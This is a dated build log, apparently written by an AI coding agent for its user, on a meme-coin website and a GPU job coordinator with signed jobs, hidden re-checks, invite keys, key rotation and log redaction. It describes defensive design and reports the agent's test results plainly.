# Build log: proof of work and what you learned

## 2026-11-21: Merged site, graphics, contributor page, Netlify

**Shipped**
- Merged the $BNH meme-coin brand (v0.4 plan) with the GitHub GPU-compute repo into one site.
- Original graphics: hoe-mast boat with a $BNH sail, GPU-chip jib, and GPU-fan portholes (`assets/boat.svg`), logo mark/favicon (`assets/mark.svg`), 1200×630 share card (`assets/og-image.png`).
- `/contribute`: a 10-second in-browser GPU check (WebGPU + WebGL), copy-ready Linux hardware commands, and a tester sign-up form (Netlify Forms, honeypot spam trap).
- Tested at phone (390 px), tablet (768 px) and desktop (1440 px) with the real fonts and the `_headers` security policy applied. Found and fixed 2 bugs: sideways scrolling on phones, and the "N" in the headline drifting off-center.
- Netlify project `boatsnhoes-dik6` created, form detection on. Internal folders (`/docs`, `/prototype`, `/prompts`) blocked from the public site.

**What you learned**
1. **Static site + forms without a server.** Netlify scans your HTML at deploy time. Any `<form data-netlify="true">` becomes a working form, and submissions show up in the Netlify dashboard. No backend code is needed.
2. **The `_headers` file works on Netlify and Cloudflare.** Both read the same format. Your Content-Security-Policy only lets the page load fonts from Google and scripts from your own domain. That is why the GPU checker lives in `assets/contribute.js` instead of a third-party script.
3. **Social share cards.** The `og:image` meta tag sets the picture people see when they paste your link in Facebook, X or Discord. It must be a full `https://` URL to a PNG or JPG, ideally 1200×630 px. SVG images don't show up.
4. **Browsers can only half-see your GPU.** WebGL and WebGPU report a GPU name, but browsers blur it for privacy. That is why the real check is the Linux `vulkaninfo` command.
5. **Rotated text can break phones.** A rotated full-width block pokes past the screen edge and lets the page scroll sideways. The fix is to shrink each block to its text width (`width: fit-content`).

## 2026-11-21 (later): Homepage back to orange/black

- You picked version A (the orbital design) from a side-by-side of all 4 homepages in the repo history and your upload.
- Restored it from git history instead of rebuilding. Changed only: footer links (they pointed at folders the site hides), a link to the GPU contributor page, an orange share image, and a phone-only icon overlap.
- **What you learned:** every version of a file lives in git history. `git show <commit>:index.html` brings back any past version without redoing the work.

## 2026-11-21 (evening): Matching pages + durable GPU job queue

**Shipped**
- /contribute, /thanks and 404 now use the same orange/black look as the homepage. The orange boat logo is also the browser-tab icon.
- GPU worker backend, Phase 1: jobs live in SQLite and survive restarts. Leases time out and requeue, retries are capped, and every step goes to an audit log. Workers refuse jobs whose signature doesn't check out.
- Tests went from 4 to 13, all passing. I also ran a real end-to-end test: coordinator, two workers, a coordinator restart mid-run, and a worker using the wrong key.

**What you learned**
1. **A lease is a timed lock.** A worker "borrows" a job for 60 seconds. If the rig crashes or goes offline, the job returns to the queue for another rig. The coordinator never waits forever on a dead machine.
2. **Idempotent means safe to repeat.** If a rig's Wi-Fi drops and it sends the same result twice, it's paid once and gets the same receipt both times.
3. **Signatures protect the miners.** Each job is signed with a secret key. A worker checks the signature before running anything, so a fake coordinator can't make your GPU run its code.
4. **Test the bad days, not just the good one.** Most of the new tests cover failures: crashes, timeouts, cheaters, duplicates, and 20 workers grabbing jobs at the same moment.

## 2026-11-22: GPU worker Phase 2 (job types + pinned AI models)

**Shipped**
- A plug-in system for job types. Each type knows how to check its input, run, and grade its results.
- The first real AI job type, `llm:generate`: short text generation on a small model through llama.cpp, the software that will drive the RX 470s.
- A model registry that records where each model comes from, its license and its size. A model can't be used until its exact fingerprint (sha256) is pinned from a real download. Nothing downloads unless you add `--yes-download`.
- 32 tests pass, up from 13. An hourly scheduled build session now continues this work and saves to your drafts branch.

**What you learned**
1. **A fingerprint (hash) proves a file is exactly the one you meant.** Change one byte of a 400 MB model and the sha256 changes completely, so a worker can detect a swapped or corrupted model before running it.
2. **Not every check proves the same thing.** For the SHA job the coordinator redoes the math, which is exact proof. For AI text it can only check that the answer looks right, which is "schema-only". Real proof needs another rig to re-run the same job and compare (Phase 4).
3. **Licenses matter before launch.** The model we picked (Qwen2.5-0.5B) is Apache-2.0, which allows commercial use. That's recorded right next to it in the registry.

## 2026-11-22 (later): GPU worker Phase 4, first slice (catching cheaters)

**Shipped**
- **Hidden re-runs.** When an AI result can only be checked for shape, the coordinator now quietly hands the same job to a *different* rig (25% of the time by default). If both answers match, both are marked confirmed. If they don't, both are held. A rig can never re-check its own work.
- **Hidden test jobs ("challenges").** You can slip in a job where you already know the answer. To the rig it looks exactly like normal work, and a wrong answer even looks accepted, so a cheater can't tell they were caught. You see the failure in a private trust report.
- **Points split by status:** confirmed, pending, unverified, held. The public view hides which jobs were tests.
- The private views (challenges, audits, trust report) are locked behind an operator password (`OPERATOR_TOKEN`). If you don't set one, they're switched off.
- Tests went from 32 to 44, all passing. Still software only: no real GPU has run any of this.

**What you learned**
1. **You can't prove a GPU did the work, but you can make cheating expensive.** If 1 in 4 answers gets re-checked by someone else, a rig that fakes answers gets caught fast. That's spot-checking, the same idea as a random bag check.
2. **A test only works if it's invisible.** My first version gave re-check jobs a longer deadline than normal jobs. That's a tell: a cheater could fake normal jobs and only work honestly on the long ones. I fixed it so re-checks copy the original's time window.
3. **"Close enough" needs a rule written down.** Two honest rigs can print the same AI answer with different spacing. The rule now: ignore spacing and line breaks, but any different word or capital letter counts as a mismatch. We'll adjust it once two real RX 470s produce answers.
4. **Agreement isn't proof.** If one person runs two rigs, they can agree on a fake answer. That's why per-worker identity (logins/keys) is one of the next jobs.

## 2026-11-22 (evening): Phase 4 finished: tie-breakers + written threat model

**Shipped**
- **Tie-breakers.** When a re-check disagrees with the original answer, the coordinator now quietly sends the same job to a *third* rig that wasn't on either side. Majority of three wins: the side it agrees with is confirmed, the other side is marked "outvoted" and its points stay held. If it agrees with neither, all three are held for a person to look at. Like audits, it looks exactly like normal work to the rig.
- If no third rig is around (say only your two RX 470s are online), the dispute simply stays held and the log says the tie-breaker never ran.
- Two new self-checks the ledger runs on itself: "did a rig break a tie on its own dispute?" and "is anything marked outvoted without a tie-breaker behind it?" A test tampers with the database on purpose to prove both checks fire.
- **Threat model written** (`docs/VERIFICATION-THREAT-MODEL.md`): 13 ways someone could cheat, what stops each one today, what's still open, and the order to fix them.
- Tests went from 44 to 51, all passing. Still software only: no real GPU output yet.

**What you learned**
1. **Two witnesses can only disagree; three can decide.** With two answers you know *something* is wrong but not who. A third independent run breaks the tie. That's the same reason juries and RAID storage use odd numbers.
2. **Majority voting has a blind spot.** If one person secretly runs two of the three rigs, they can outvote the honest one. That's why per-worker identity is now the top item: voting only means something if the voters are really different people.
3. **Who picks the checker matters as much as the check.** Right now an audit goes to whichever rig asks first. A cheater who asks very fast gets to check their own friends more often. The fix (random assignment) is on the list.
4. **Spot-check math:** at a 25% audit rate, a rig faking 10 answers gets caught about 94% of the time, as long as the checker is honest. The chance of escaping is 0.75 multiplied by itself 10 times.

## 2026-11-22 (night): GPU worker Phase 5 (simulated reward reports)

**Shipped**
- **Reward reports.** For any time period, the coordinator can now total up each rig's simulated points: how many results it got accepted, how its points split across confirmed, unverified, pending and held, and how many points count ("payable"). It also lists each rig's activity: jobs borrowed, wrong answers, timeouts, bad submissions.
- **A written, versioned scoring rule** (`sim-points-v1`): confirmed and unverified points count; pending and held don't. If the rule ever changes it gets a new name (v2), so old reports can always be re-checked under the rule they used.
- **A fingerprint on every report.** Each report carries a sha256 of its contents. The same database and the same dates always produce the same fingerprint, and `python -m app.rewards verify report.json` re-runs the report and points at any line that changed, or tells you the file was edited.
- The report is operator-only and never names hidden test jobs, answers, prompts or secrets.
- Tests went from 51 to 61, all passing. I also ran it for real: a coordinator process, two demo workers, the report over HTTP (403 without the operator password), then the command-line report and verify ("OK: report matches the ledger"). Points are simulation bookkeeping only: no tokens, no money.

**What you learned**
1. **Spot-checking only works if you pay for unchecked work.** If only re-checked answers counted, three out of four honest jobs would never pay. So unchecked ("unverified") work counts, and the deterrent is that any fake that does get checked is held. The open question for you: should getting caught also cost a rig its other unchecked points? That's on your to-do list as a v2 decision.
2. **Version your rules like you version software.** A report says which scoring rule made it. Change the rule and old reports still re-check under the old one, instead of silently changing past numbers.
3. **Deterministic means repeatable.** No clock time and no random numbers go into a report, just the database and the dates you pick. That's what lets anyone with a copy of the ledger reproduce the exact same fingerprint.
4. **A report can leak secrets by timing.** A hidden test that a rig fails shows up as "held" right away. If rigs could watch a live report, they'd guess which jobs were tests. So reports are operator-only, and should be published only after the period ends.

## 2026-11-22 (late night): Rigs now need an invite and their own key

**Shipped**
- **Invite codes.** A rig can't join on its own anymore. You (the operator) make a one-time code for it, tied to an owner name: `python -m app.workers enroll --owner owner-gpu0`, or through the API with your operator password. A code works once and expires after a day by default.
- **Each rig gets its own key.** The rig trades the code for a private key, shown once. It sends that key with every "give me a job" and every answer. The coordinator only keeps a fingerprint (sha256) of each key, so even someone who copies the database can't log in as a rig.
- **No pretending to be someone else.** A rig's key only works for its own name. Trying another rig's name, a made-up key or no key gets refused. An invite code can't be used to take over a name that's already taken.
- **One owner never checks themselves.** Hidden re-checks and tie-breakers now skip every rig with the same owner, not just the same rig. A new self-check flags it if that ever happens anyway.
- **Kick a rig out.** `python -m app.workers revoke <rig>` blocks its key right away and hands any job it was holding to someone else.
- The demo worker saves its key in a private file (only your user can read it) on the first run and reuses it after.
- Tests went from 61 to 73, all passing. I also ran it for real: a coordinator process, one invite from the API and one from the command line, two demo workers, a used invite refused, a saved key reused, and a revoked rig refused. Still software only: no real GPU yet.

**What you learned**
1. **Invite once, then use a key.** The invite proves the operator said yes. The key proves "this is the same rig as before" on every request after. Splitting the two means a leaked old invite is useless, and a leaked key only affects one rig, which you can revoke.
2. **Store fingerprints of passwords, not the passwords.** The coordinator saves only the sha256 of each key. When a rig sends its key, the coordinator fingerprints it and compares. If someone steals the database, they get fingerprints that can't be turned back into keys.
3. **A name isn't a person.** Keys stop one rig from pretending to be another, but they can't tell you whether two rigs belong to the same person. That's what the owner label is for, and it's only as honest as the person handing out invites. One invite per real person is your job.
4. **Your own two cards count as one owner.** If both RX 470s get the same owner label, they'll never re-check each other, so with just those two online no re-check would ever run. For your two-card test, give them two labels and keep in mind that your cards agreeing proves less than strangers agreeing.

## 2026-11-22 (overnight): Audits now go to a random rig, not the fastest one

**Shipped**
- **Random auditor pick.** Before, a hidden re-check went to whichever rig asked for work next. A group of cheaters who asked very often got more re-checks, including re-checks of each other. Now, the moment a re-check (or tie-breaker) is created, the coordinator draws one rig at random from the rigs that are allowed to do it, and only that rig can pick it up. Asking faster doesn't help anymore.
- **Who's allowed:** not the rig that did the original, not any rig with the same owner, not a revoked rig, and only rigs that have checked in during the last 5 minutes (`AUDITOR_ACTIVE_SECONDS`), so a re-check isn't handed to a rig that's switched off.
- **If the pick doesn't show up** within 2 minutes (`AUDIT_ASSIGN_SECONDS`), gets revoked, or drops the job, the coordinator draws again and skips the previous pick when someone else is available. If nobody is allowed yet, the re-check waits and is drawn when the next rig checks in.
- The pick is private: rigs can't see it in the job view or the job they receive. You see it as `assigned_worker` in the operator audits list.
- A new self-check flags any re-check that was done by a rig it wasn't assigned to. A test tampers with the database to prove it fires.
- Tests went from 73 to 82, all passing. One test gives 60 re-checks to three rigs where the same rig always asks first: under the old rule it would get all 60; now each gets a fair share. I also broke the new rule on purpose (let anyone grab a re-check again) and 4 of the new tests failed, so they really catch the old behavior. Still software only: no real GPU yet.

**What you learned**
1. **Fair isn't the same as first-come.** First-come rewards whoever is fastest, and in a network the fastest asker can be a script. A random draw gives every eligible rig the same chance, no matter how often it asks.
2. **Random has to mean unpredictable.** The draw uses the computer's secure randomness (the same kind used to make passwords), so nobody can guess the next pick from the last ones. Tests use a fixed "seed" instead, so the same test always plays out the same way.
3. **Every assignment needs a timeout.** If you hand a job to one rig and that rig unplugs, the job would sit forever. So each pick has a 2-minute window, then someone else gets a turn.
4. **This makes cheating rings weaker, not impossible.** If 2 of 10 active rigs are in a ring, a ring member checks a friend's work only about 2 times in 10. Getting more chances means getting more invite codes, which is why handing out one code per real person matters.

## 2026-11-22 (early morning): Only the coordinator can sign jobs now

**Shipped**
- **A lock only the coordinator has the key to.** Every job the coordinator hands out carries a signature, so rigs can tell a real job from a fake one. Before, that signature used one shared password (`PROTOTYPE_SECRET`) that every rig also had to know, which meant any rig could make fake jobs that looked real to the other rigs. Now the coordinator signs with a private key (Ed25519) that never leaves its machine, and rigs check with the matching public key, which can check signatures but can't make them. Closes threat model item #9.
- **The private key is guarded.** It's created on first start in `data/coordinator-signing.key`, readable only by your user. If the file's permissions let other users read it, the coordinator refuses to start and tells you the `chmod 600` command to fix it.
- **Rigs remember the coordinator ("pinning").** On its first run the demo worker saves the coordinator's public key and prints a short fingerprint like `0c74-ea31-24dd-92f4` for you to compare. If a different coordinator ever answers at that address, the rig stops instead of taking its jobs. You can also hand rigs the key directly (`--coordinator-key`), which is safer than trusting the first answer.
- `python -m app.signing` prints the public key and fingerprint. `GET /v1/coordinator/key` serves the same thing. `PROTOTYPE_SECRET` is retired.
- Tests went from 82 to 89, all passing. I also broke the check on purpose (ignored which key signed a job) and 3 tests failed, so they really catch it. Then I ran it for real: a coordinator, a demo worker that pinned the key and finished a job, and a second "impostor" coordinator on the same address that the worker refused to work for. Still software only: no real GPU yet.

**What you learned**
1. **A shared password can't prove who wrote something.** If everyone who checks a signature can also make one, a signature only proves "someone in the group". A public/private key pair splits those powers: one secret key signs, and anyone can check with the public key.
2. **A public key is safe to publish.** It's on an open web address on purpose. The only thing to protect is the private key file, the same way you'd protect a wallet seed phrase.
3. **The first handshake is the weak spot.** Pinning protects a rig from every later impostor, but the very first contact trusts whoever answers. That's why reading out the fingerprint (or giving the key directly) matters, just like checking a new phone number with a friend in person.
4. **Old jobs break on purpose.** Jobs signed the old way are now refused, so start from a fresh database. Security changes often mean "old things stop working", and that's better than quietly accepting them.

## 2026-11-22 (morning): Jobs and receipts now say which version and which model

**Shipped**
- **Jobs carry a version number.** Every job the coordinator signs now says which layout it uses (`bnh-job/1`). If a rig gets a job in a layout it doesn't know, it refuses instead of guessing. Jobs saved before today are marked `bnh-job/0` and refused with a clear message.
- **AI jobs name their exact model file.** An `llm:generate` job now carries the fingerprint (sha256) of the pinned model file, inside the signature. Re-checks and tie-breakers copy the fingerprint from the original job, so if you re-pin the registry later, old jobs still mean what they meant.
- **Rigs check their own model first.** Before running anything, a rig compares the job's model fingerprint with the one it pinned itself. Different or missing means "refuse".
- **Answers come with a receipt.** A rig's answer now also says which receipt layout it uses (`bnh-receipt/1`), which job version it ran, a fingerprint of the input it ran, and which model it used. The coordinator refuses any receipt that doesn't match the job, logs it as `receipt_mismatch`, and counts it as a bad submission in reward reports. The rig keeps its job and can send a correct receipt.
- `/health` now lists the versions the coordinator speaks. Two new self-checks catch a re-check that doesn't match its original job, or an AI job saved without a model fingerprint.
- Tests went from 89 to 97, all passing. I switched off each new check one at a time (receipt matching, the rig's model check, re-checks copying the original fingerprint) and the matching tests failed every time, so they really catch it. I also ran it for real: a coordinator process and a demo worker finished a versioned job, and an old-style answer without a receipt was refused with "unsupported receipt_version". Still software only: no real GPU yet.

**What you learned**
1. **Version numbers are for the future.** Today there's only version 1. The point is that when version 2 comes, an old rig says "I don't understand this" instead of quietly doing the wrong thing.
2. **Pin the meaning at creation time.** A job records the model fingerprint when it's made. If it only said "use the registry's model", re-pinning the registry would change what old jobs ask for, and a re-check could run a different model than the original.
3. **A receipt is a claim, not proof.** A cheating rig can copy the right fingerprints into its receipt without running anything. These checks catch honest mistakes (wrong model file, outdated rig software, an answer sent to the wrong job). Hidden re-checks and test jobs are still what catch liars.
4. **Refuse loudly, change nothing.** A bad receipt doesn't cost the rig its job or touch the points. It just gets a clear error and a line in the log, so a misconfigured rig is easy to spot and fix.

## 2026-11-22 (midday): Reward reports now carry the coordinator's signature

**Shipped**
- **Signed reports.** The coordinator can now sign a reward report for a period that's already over: `python -m app.rewards report --sign --out report.json`. The file gets a "signature" section with the coordinator's public key, its short fingerprint, and the signature itself. It's the same key that already signs jobs, but the signed message is labeled as a report, so a report signature can never be passed off as a job.
- **Anyone can check it, no database needed.** `python -m app.rewards verify report.json --no-db --public-key <key>` says "OK" only if the coordinator signed this exact file. Change any number and the check fails. Change the number *and* recompute the file's fingerprint, and the signature check fails instead.
- **It won't sign too early.** A period that hasn't ended yet is refused (its numbers can still change, and a live per-job view could give away hidden tests). It also won't sign a report that fails its own self-checks, and it won't make up a new key if the key file is missing.
- The operator API does the same with `?sign=true`.
- Tests went from 97 to 109, all passing. I switched off each new check one at a time (the signature check, the "period must be over" rule, the trusted-key comparison, the report label) and a test failed every time. I also ran it for real: a coordinator, a demo worker that finished two jobs, a signed report that checked out offline and against the ledger, an edited copy that was refused, and the API refusing to sign a period that was still open. Still software only: no real GPU yet.
- Also fixed an out-of-date line in the prototype README that still said audits were first-come (that was fixed in 0.5.8).

**What you learned**
1. **A signature answers "who said this?", not "is it true?".** Signing a report stops anyone from changing it after it's issued, and proves it came from your coordinator. It doesn't stop the coordinator from signing wrong numbers. Checking the numbers still means re-running the report against a copy of the database.
2. **One key, many jobs, so label what you sign.** The coordinator's key signs jobs and now reports. Each signed message says what it is (`purpose`), so nobody can take a signature from one kind of message and reuse it on another.
3. **Checking against the key inside the file proves nothing on its own.** A forger can sign with their own key and put that key in the file. That's why the checker asks for the key you already trust, and warns you to compare fingerprints when you don't give one.
4. **Sign only what's finished.** A report for a period that's still running can change minutes later. Signing it would put your name on numbers that are about to be wrong.

## 2026-11-22 (afternoon): The coordinator now keeps a clean diary and can say how it's doing

**Shipped**
- **A diary in a machine-readable format (structured logs).** Every time something happens, the coordinator writes one line like `{"ts": "...", "level": "info", "msg": "job leased", "job_id": "...", "worker_id": "wk-a"}`. One line per request (what was asked, the answer code, how many milliseconds it took) and one line per important moment: job created, job handed out, answer accepted or refused, rig joined, rig kicked out. Refused keys, wrong operator passwords and bad receipts are logged as warnings with the reason.
- **A tracking number on every request.** Each request gets an id, sent back in the `X-Request-ID` header. If a rig reports an error, you can find the exact matching line in the coordinator's log.
- **Nothing secret goes in the diary.** No rig keys, no operator password, no invite codes, no prompts, no answers, no web-address extras. If code ever tries to log a field named like a secret, it's replaced with `[redacted]`. A hidden test job is logged exactly like a normal job. So a log is safe to paste into a bug report (but still don't hand it to rigs: it shows *when* you used operator tools).
- **Two health checks.** `GET /health` is public: "ok" (200) when the database works, "down" (503) when it doesn't, without leaking file paths. `GET /v1/operator/health` is behind your operator password and gives plain-language warnings: no rigs online, re-checks stuck because no rig with a different owner is around, jobs past their deadline, and any self-check failures.
- `LOG_FORMAT=json` (default) or `text` for reading in a terminal, `LOG_LEVEL=info` by default.
- Tests went from 109 to 127, all passing. One test runs a whole session and then searches the log for every key, password, code, prompt and answer it used: none show up. I broke each safety rule on purpose once (turned off redaction, logged the full web address, logged a key under a different name, skipped the database check) and a test failed every time. I also ran it for real: a coordinator with JSON logs, a demo worker finishing a job, a fake key refused and found in the log by its tracking number, and both health pages. Still software only: no real GPU yet.

**What you learned**
1. **Logs are for machines first.** A sentence like "worker wk-a got job 123" is easy to read but hard to search. Named fields (`worker_id`, `job_id`) let a tool answer "show me everything rig wk-a did today" in one command.
2. **Logs are where secrets leak.** Teams often protect the database and then print passwords into log files that get copied everywhere. The rule here: messages are fixed phrases, data goes in named fields, and secret-looking field names are blanked automatically.
3. **"Alive" and "healthy" are different questions.** The public check answers "is it up?" for a monitor. The operator check answers "is it doing its job?", like re-checks that can't run because every online rig has the same owner.
4. **Your two-card test will show a warning, on purpose.** If both RX 470s share one owner label, the operator health page will say re-checks are waiting for an eligible auditor. That's the system telling you it won't let one person check their own work.

## 2026-11-22 (10:18 UTC): Anyone can now re-check the reward numbers, not just the signature

**Shipped**
- **A shareable copy of the ledger.** A signed report proves the coordinator issued it, but not that the numbers are right. To check the numbers you need the records they came from. `python -m app.ledger_copy export --until <time> --out ledger-copy.sqlite3` now makes a cleaned-up copy of the ledger up to the end of a finished period. Anyone with that copy, the signed report and your public key can run `python -m app.rewards verify report.json --db ledger-copy.sqlite3 --public-key <key>` and get "OK" only if the report matches the records.
- **What's taken out:** rig keys (even their scrambled form), invite codes, prompts, answers, the right answers to hidden tests, job signatures and the free-text notes in the diary. Owner names become `owner-1`, `owner-2`, and so on: two rigs with the same owner still get the same label, so the "nobody checks their own work" rule can still be checked.
- **What stays:** who did which job, which job re-checked which, when things happened, points and how each result settled. That's enough to re-run the report and every self-check (no rig audited itself, no rig audited a rig with the same owner, every outvoted result has a tie-breaker behind it).
- **It refuses** a period that isn't over, a period where any job or re-check is still waiting, a ledger that fails its own self-checks, and overwriting an existing file. Deleted data is wiped from the file, not just hidden, and the copy is built under a temporary name so a crash never leaves a half-cleaned copy.
- **Checking a copy never changes it.** Reports and checks open a copy read-only, so the file's fingerprint (sha256) stays the same as when you published it. A report that reaches past the copy's end date is refused.
- Tests went from 127 to 137, all passing. One test searches every byte of a copy for each prompt, answer, test answer, key, code, signature and real owner name used: none show up. I switched off six safety checks one at a time (wiping, fingerprint scrambling, the "still waiting" check, the end-date guard, read-only opening, removing diary notes) and a test failed every time. I also ran it for real: a coordinator and a demo worker, an export refused while a job was still queued, then a signed report that checked "OK" against the copy, no secrets in it, and the same fingerprint after checking. Still software only: no real GPU yet.

**What you learned**
1. **A signature and a re-check answer different questions.** The signature says "this came from us and nobody changed it". Re-running the numbers from the records says "and the math is right". Together they're much stronger than either alone.
2. **Share the shape, not the secrets.** Outsiders don't need the prompts or answers to check fairness. They need to know who did what and who checked whom. Swapping real names for `owner-1` keeps the "same person?" question answerable without saying who the person is.
3. **Deleting isn't erasing.** A database often keeps deleted rows in the file until it's compacted. The copy turns on "overwrite deleted data" and compacts the file, and a test reads the raw bytes to prove the secrets are really gone.
4. **Every transparency step has a price.** The copy shows which past jobs were hidden tests (not what was in them). That's what lets outsiders confirm nobody graded their own homework, but it's best shared a while after the period ends. Where to post reports and copies is your call (added to your to-do list).

## 2026-11-22 (evening): A one-command checkup for the GPU rig

**Shipped**
- **`python -m app.hw_inventory --out inventory.json`.** Run it on the Ubuntu machine with the two RX 470s and it writes one JSON file that answers the questions the roadmap's "immediate next action" asks: which Ubuntu, which kernel, which graphics cards are plugged in (with their PCI ID numbers), which driver each card uses, what Vulkan can see (card name, driver, Mesa version), and whether your user is allowed to open each card's compute device in `/dev/dri`.
- **It explains what it found in plain words.** For example: "02:00.0: kernel driver is 'radeon', not amdgpu", "Vulkan only sees a software (CPU) renderer", "lspci sees 2 AMD card(s) but Vulkan sees 1", or "Your user can't open /dev/dri/renderD129".
- **It only looks, it never touches.** It may run exactly three commands (`uname -r`, `lspci -nnk`, `vulkaninfo --summary`), with no shell and no sudo. Anything else is refused. If a tool is missing it tells you the Ubuntu package name and stops there: installing things, switching drivers or adding yourself to a group stays your decision.
- **It blanks private details.** The machine's name, your username and device serial-style IDs (UUIDs) become `[host]`, `[user]` and `[uuid]` before anything is printed or saved. It won't overwrite an existing report.
- **It never claims more than it knows.** Every report says `"proves_inference": false`: seeing a card is not the same as running AI on it.
- Tests went from 137 to 151, all passing. I switched off nine rules one at a time (the command allowlist, UUID blanking, the CPU-only warning, the card-count check, the render-node check, the wrong-driver warning, the "not proof" flag, dropping unneeded fields, the no-overwrite rule) and a test failed every time. I also ran it for real in my cloud sandbox, which has no GPU: it correctly said `lspci` and `vulkaninfo` aren't installed and that there are no GPU devices, and refused to overwrite its own file on the second run. The sample command outputs in the tests are written in the format those tools print; they are not from your rig. Still software only: no real GPU yet.

**What you learned**
1. **Seeing a card is step zero, not proof.** Linux can list a graphics card even when nothing can compute on it. The ladder is: the card shows up on PCI → the right driver (`amdgpu`) is attached → Vulkan lists it → a tiny test program runs on it → a real AI job runs on it. This tool checks the first three rungs.
2. **Watch out for llvmpipe.** If Vulkan only lists "llvmpipe", it's pretending: that's a software version of a GPU running on your processor. Something can "work on Vulkan" and never touch the RX 470s. The tool warns about this.
3. **The `render` group is the permission slip.** On Ubuntu, compute programs talk to a card through `/dev/dri/renderD128`, `renderD129`, and so on. If your user isn't allowed to open those, everything fails with confusing errors. The tool checks that up front.
4. **Diagnostics should be boring and safe.** A checkup tool that installs or "fixes" things can break a working machine. Read-only plus a clear report means you can run it any time without worrying.

## 2026-11-22 (night): New rigs and rigs caught cheating now get checked more often

**Shipped**
- **The re-check rate now depends on the rig's record** (`audit-tier-v1`). Before, every rig had the same 1-in-4 chance of having an AI answer secretly re-run by another rig. Now there are three tiers:
  - **New** (fewer than 5 answers that another rig or a hidden test has confirmed): re-checked half the time.
  - **Suspect** (failed a hidden test job, or lost a 2-against-1 vote even once): every answer is re-checked.
  - **Established** (everyone else): the normal 1-in-4.
  It's never lower than the normal rate, so `AUDIT_RATE=1` still checks everything. Three new settings: `AUDIT_RATE_NEW`, `AUDIT_RATE_SUSPECT`, `AUDIT_NEW_UNTIL`.
- **Only you can see the tier.** The operator trust report (`/v1/workers/<id>/trust`) now shows `audit_tier`, the rate that applies, `checks_passed` and `strikes`. `/v1/audits` lists the rule in force. The operator health page names any rig with a strike and suggests you look at it. Rigs never see their tier: it's not in any reply, job or public log line.
- **It changes checking, not points.** A strike doesn't take points away. Whether caught cheaters should lose points is still your decision (scoring v2, already on your list).
- Tests went from 151 to 158, all passing. I switched off five parts one at a time (the tier lookup, the strike rule, the "never below normal" floor, counting a lost vote as a strike, the health warning) and a test failed every time. I also ran it for real: started the coordinator, enrolled a rig with an invite code, and its trust report said `new` at rate 0.5; without the operator password the report was refused (403). Still software only: no real GPU yet.

**What you learned**
1. **Spend your checking where the risk is.** Re-running jobs costs other rigs' time. A rig with a long clean record needs fewer checks than a stranger, and a rig that was just caught needs every answer checked.
2. **"Trust" here is just a count.** "Established" means "5 answers matched someone else's", nothing more. Two friends who check each other can fake that, which is why hidden test jobs (whose right answer only you know) matter: those can't be faked by agreeing.
3. **Don't tell people they're being watched.** If a rig knew it was "suspect", it could behave until it isn't. So the tier lives only in your operator views.
4. **Separate "check more" from "punish".** Extra checks are cheap and reversible. Taking points away is a policy choice with real fairness questions (what if the GPU just gave a slightly different answer?), so it stays your call.

## 2026-11-22 (13:15 UTC): The coordinator's signing key can now be replaced without visiting every rig

**Shipped**
- **`python -m app.key_rotation rotate`.** Every job is signed with the coordinator's private key, and every rig remembers ("pins") the matching public key so a fake coordinator can't sneak in. The catch: until now, replacing the key meant every rig refused to work until someone fixed it by hand. Now, with the coordinator stopped, one command makes a new key and writes a short **handover note**: "old key → new key, handover #1, at this time", signed by **both** keys. The note goes into a public file next to the key, then the new key takes over and the old private key is thrown away. `python -m app.key_rotation show` lists the handovers.
- **Rigs follow the handover on their own.** The coordinator's public key page now also lists the handover notes. A rig that sees a new key checks the chain of notes from the key it pinned to the new one (each signed by both keys, numbered in order, each starting where the last ended, no key used twice, never backwards). If it all checks out it updates its pin and says so; otherwise it stops, exactly like before.
- **Jobs already waiting in line still work.** A job signed with the old key gets re-signed with the new key when a rig picks it up, but only if its old signature really came from one of our retired keys. A job signed by anyone else (say, someone edited the database) is passed along untouched, so the rig refuses it. Every re-sign is written to the audit trail.
- **Safe if the power cuts out mid-way.** If the machine dies before the handover note is saved, nothing changed. If it dies after, the coordinator won't start until you run `rotate` again, which finishes the same handover instead of making a second one. It also won't start if the key file doesn't match the end of its handover history.
- Tests went from 158 to 168, all passing. I switched off ten rules one at a time (old-key signature, new-key signature, numbering, linking, no reuse, the start-up check, finishing an interrupted rotation, the rig's chain check, re-signing on pickup, refusing to re-sign a stranger's signature) and a test failed every time. I also ran it for real: started the coordinator, a demo rig pinned key `7957-…`, queued a job, stopped the coordinator, rotated to `65e2-…`, restarted. The rig printed "Coordinator key rotated: 7957-… → 65e2-… (each step signed by both keys)", picked up the old job (re-signed, logged) and it was accepted. Still software only: no real GPU yet.

**What you learned**
1. **Pinning and rotating pull in opposite directions.** Pinning says "never accept a new key"; real systems still need to replace keys sometimes. A handover signed by the old key is how you change the lock without giving a stranger the chance to.
2. **Why both keys sign.** The old key's signature says "I hand over to this key". The new key's signature proves the new key actually exists and agrees, so nobody can point the chain at a key they made up or copied.
3. **A handover can't fix a stolen key.** If someone has your old private key, they can sign a handover to *their* key too. Handovers are for planned changes (say, moving the coordinator to a new machine). After a suspected theft, give each rig the new key directly.
4. **Write the note first, then swap.** Saving the handover before swapping keys means a crash leaves either "nothing changed" or "finish the swap", never a coordinator with a key nobody can follow.

## 2026-11-22 (14:15 UTC): Rigs that keep letting their audits go now show up

**Shipped**
- **A new line in each rig's trust report: `audit_follow_through`.** Since 0.5.8 the coordinator hands each secret re-check (audit) to one rig chosen at random, so a rig can't *grab* the audits it likes. But it could still quietly *let go* of ones it doesn't like, and they'd just move on to another random rig. Now every rig's report shows how many audits it was **assigned**, how many it **completed**, and how many it **dropped**, split three ways:
  - **not claimed:** it was picked but never picked the job up in time (`AUDIT_ASSIGN_SECONDS`, default 2 minutes). This is a new private diary entry, `audit_assignment_expired`.
  - **lease expired:** it picked the job up, then went silent until its time ran out.
  - **refused:** it sent back an answer that failed the basic shape check (for example, blank).
- **The health page warns you.** `/v1/operator/health` now lists every rig's drop count (`audit_dropouts`) and adds a plain-language warning for any rig at or above `AUDIT_DROP_WARN` (default 3). The warning says outright that a rig that simply went offline looks exactly the same.
- **Counted fairly.** If a rig is picked again for the same audit (because nobody else can do it), it's judged on its latest pick only, so an old lease doesn't excuse a new no-show. A rig that took a job and timed out is counted once, not twice. If you revoke a rig, the audits it was holding aren't counted against it: that was your doing.
- **It only watches, it doesn't punish.** Drops don't change points or how often the rig itself is checked. Whether they should is your call (added to your to-do list). Rigs never see these counts or the new diary entry.
